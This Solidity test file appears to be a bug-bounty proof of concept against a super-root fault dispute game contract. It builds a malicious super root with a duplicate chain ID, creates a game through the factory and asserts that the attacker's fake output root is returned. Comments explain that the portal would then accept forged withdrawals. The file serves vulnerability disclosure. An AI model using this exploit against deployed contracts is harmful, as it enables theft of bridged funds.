pragma solidity ^0.8.15;

import { Encoding } from "src/libraries/Encoding.sol";
import { Hashing } from "src/libraries/Hashing.sol";
import { Types } from "src/libraries/Types.sol";
import { Claim } from "src/dispute/lib/Types.sol";
import { ISuperFaultDisputeGame } from "interfaces/dispute/ISuperFaultDisputeGame.sol";
import { SuperFaultDisputeGame_TestInit } from "test/dispute/SuperFaultDisputeGame.t.sol";

/// @title SuperRootDup_Demo
/// @notice Concrete demonstration that a game with duplicate chainId super root can be created
/// and rootClaimByChainId returns the attacker's root.
/// This is the key demonstration for the bounty: the on-chain system allows a malicious root to be extracted.
contract SuperRootDup_Demo is SuperFaultDisputeGame_TestInit {
    function test_real_game_with_dup_super_exposes_attacker_root() public {
        // Build malicious super root with duplicate chainId.
        // First entry = attacker's completely fake output root.
        // This root can be chosen so that the corresponding messagePasserStorageRoot "contains"
        // a withdrawal the attacker wants to claim on L1.
        bytes32 attackerRoot = bytes32(uint256(0xbadbadbadbadbadbadbadbadbadbadbadbadbadbadbadbadbadbadbadbadb));
        bytes32 honestRoot = bytes32(uint256(0x600d600d600d600d600d600d600d600d600d600d600d600d600d600d600d));

        Types.OutputRootWithChainId[] memory roots = new Types.OutputRootWithChainId[](2);
        roots[0] = Types.OutputRootWithChainId({ chainId: 10, root: attackerRoot });
        roots[1] = Types.OutputRootWithChainId({ chainId: 10, root: honestRoot });

        Types.SuperRootProof memory malicious = Types.SuperRootProof({
            version: bytes1(uint8(1)),
            timestamp: uint64(validl2SequenceNumber),
            outputRoots: roots
        });

        bytes memory extraData = Encoding.encodeSuperRootProof(malicious);
        Claim rootClaim = Claim.wrap(Hashing.hashSuperRootProof(malicious));

        // Create the game via the factory - this is what an attacker does.
        // The only on-chain check for the super proof content is the hash binding in initialize.
        ISuperFaultDisputeGame game = ISuperFaultDisputeGame(
            payable(address(disputeGameFactory.create{ value: initBond }(GAME_TYPE, rootClaim, extraData)))
        );

        // This is the killer: the game returns the attacker's root for chain 10.
        bytes32 returnedRoot = game.rootClaimByChainId(10).raw();

        assertEq(returnedRoot, attackerRoot, "rootClaimByChainId must return the attacker's root when dup is first");

        // In the portal, if this game is proper + respected + defender win,
        // proveWithdrawalTransaction will do:
        // outputRootClaim = game.rootClaimByChainId(localChainId)
        // and accept withdrawals proven against attackerRoot.
        // This is the direct demonstration of the broken trust for fund movement.
    }
}
